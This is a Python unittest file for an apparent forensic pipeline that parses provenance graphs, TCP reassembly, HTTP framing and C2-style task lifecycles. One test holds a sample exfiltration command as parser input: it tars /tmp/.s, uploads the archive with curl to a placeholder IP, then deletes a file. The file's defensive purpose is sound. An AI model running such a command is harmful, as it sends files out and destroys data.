import sys
import unittest
from pathlib import Path

sys.path.insert(0,str(Path(__file__).resolve().parents[1]/'src'))
from build_execution_graph import exec_components, semantic_edge
from build_chain_relations import command_references, search
from extract_application_evidence import assemble, parse_request
from extract_control_evidence import decode_json_body, parse_response
from recover_upload_evidence import assemble_upload
from build_task_lifecycles import pair_http, outcome, instructions


class Stage3Tests(unittest.TestCase):
    def test_exec_requires_pid_and_both_times(self):
        nodes={'a':{'type':'Process','pid':'44','seen time':'10','raw_csv_line':2},
               'b':{'type':'Process','pid':'44.0','start time':'10','raw_csv_line':3},
               'c':{'type':'Process','pid':'44','start time':'11','raw_csv_line':4},
               'd':{'type':'Process','pid':'45','start time':'10','raw_csv_line':5}}
        edges=[{'from':'a','to':x,'type':'WasTriggeredBy','operation':'execve','time':'10'} for x in ('b','c','d')]
        groups,mapping,witness=exec_components(nodes,edges)
        self.assertEqual(mapping['a'],mapping['b'])
        self.assertNotEqual(mapping['a'],mapping['c'])
        self.assertNotEqual(mapping['a'],mapping['d'])
        self.assertEqual(len(witness),1)

    def test_prov_directions_and_load_filter(self):
        for typ in ('Used','WasGeneratedBy','WasDerivedFrom','WasTriggeredBy'):
            edge=semantic_edge({'from':'dependent','to':'predecessor','type':typ,'operation':'open','time':'1','raw_csv_line':2})
            self.assertEqual((edge['source_raw'],edge['target_raw']),('predecessor','dependent'))
        self.assertFalse(semantic_edge({'from':'a','to':'b','type':'Used','operation':'load','time':'1','raw_csv_line':2})['path_traversable'])

    def test_wrap_retransmit_conflict_and_gap(self):
        segments=[(0xfffffffc,b'abcd',1),(0,b'ef',2),(0,b'ef',3)]
        self.assertEqual(assemble(segments,0xfffffffc)[:3],(b'abcdef',False,False))
        self.assertTrue(assemble([(100,b'abcd',1),(102,b'XX',2)],100)[1])
        self.assertTrue(assemble([(100,b'ab',1),(104,b'ef',2)],100)[2])
        self.assertEqual(assemble_upload(segments,0xfffffffc)[:3],(b'abcdef',False,False))

    def test_http_framing_and_ambiguous_headers(self):
        self.assertFalse(parse_request(b'POST /x HTTP/1.1\r\nContent-Length: 4\r\n\r\nab')['body_complete_under_content_length'])
        self.assertIsNone(parse_request(b'POST /x HTTP/1.1\r\nContent-Length: 2\r\nContent-Length: 3\r\n\r\nabc'))
        self.assertIsNone(parse_request(b'POST /x HTTP/1.1\r\nContent-Length: -2\r\n\r\n'))
        self.assertFalse(parse_response(b'HTTP/1.1 200 OK\r\nContent-Length: 10\r\n\r\nabc')['body_complete_under_content_length'])
        parsed=parse_response(b'HTTP/1.1 200 OK\r\nContent-Length: 4\r\n\r\ne30=')
        self.assertEqual(parsed['decoded_json'],{})
        self.assertEqual(decode_json_body(b'not base64')[0],None)

    def test_exact_intent_refs_preserve_unexpanded_home(self):
        refs=command_references('tar -P -zcf /tmp/x.tar.gz /tmp/.s && curl -F "data=@/tmp/x.tar.gz" http://1.2.3.4:8/file/upload; rm ~/x')
        pairs={(r['literal'],r['role']) for r in refs}
        self.assertIn(('/tmp/x.tar.gz','write'),pairs)
        self.assertIn(('/tmp/x.tar.gz','read'),pairs)
        self.assertIn(('~/x','delete'),pairs)
        self.assertNotIn(('/home/erfan/x','delete'),pairs)

    def test_time_monotone_paths(self):
        adj={'exec:a':[{'source':'exec:a','target':'host:f','time_ns':10}],
             'host:f':[{'source':'host:f','target':'exec:b','time_ns':9},
                       {'source':'host:f','target':'exec:c','time_ns':11}]}
        reached,_,state,_=search('exec:a',0,adj)
        self.assertNotIn('exec:b',reached)
        self.assertIn('exec:c',reached)
        self.assertEqual(state,'COMPLETE_WITHIN_HOP_BOUND')

    def test_task_result_outcomes_and_fifo_pairing(self):
        self.assertEqual(outcome({'exit_code':'0','status':'0'}),'AGENT_REPORTED_SUCCESS')
        self.assertEqual(outcome({'exit_code':'-1','status':'124'}),'AGENT_REPORTED_TIMEOUT')
        self.assertEqual(outcome({'exit_code':'1','status':'1'}),'AGENT_REPORTED_FAILURE_OR_NONZERO')
        request={'request_id':'q1','epoch_id':'e','source_ip':'a','source_port':1,'destination_ip':'b','destination_port':2,'first_packet_ordinal':1,'first_timestamp_ns':10}
        response={'response_id':'s1','epoch_id':'e','source_ip':'b','source_port':2,'destination_ip':'a','destination_port':1,'first_packet_ordinal':2,'first_timestamp_ns':20,'status_code':200}
        pairs,uq,us,interim=pair_http([request],[response])
        self.assertEqual(pairs[0]['request_id'],'q1'); self.assertFalse(uq); self.assertFalse(us); self.assertEqual(interim,[])

    def test_instruction_parser_does_not_execute(self):
        self.assertEqual(instructions([{'id':'x','command':'Yw=='}])[0]['id'],'x')
        with self.assertRaises(ValueError): instructions([{'command':'Yw=='}])


if __name__=='__main__':
    unittest.main()
